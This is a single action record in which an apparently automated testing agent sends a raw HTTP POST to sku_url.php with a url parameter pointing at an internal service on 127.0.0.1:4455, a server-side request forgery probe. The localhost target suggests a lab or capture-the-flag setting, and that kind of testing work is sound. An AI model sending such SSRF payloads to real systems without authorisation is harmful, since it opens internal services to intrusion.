# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试用原始报文模式直接发送POST请求，观察sku_url.php是否转发原始body到/sku_process

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, send raw HTTP packet to sku_url.php with POST body forwarded to /sku_process","directly_call_identifier":"ssrf_probe_sku_process_raw_packet","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","packet":"POST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 37\n\nurl=http://127.0.0.1:4455/sku_process","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"尝试用原始报文模式直接发送POST请求，观察sku_url.php是否转发原始body到/sku_process"}
```

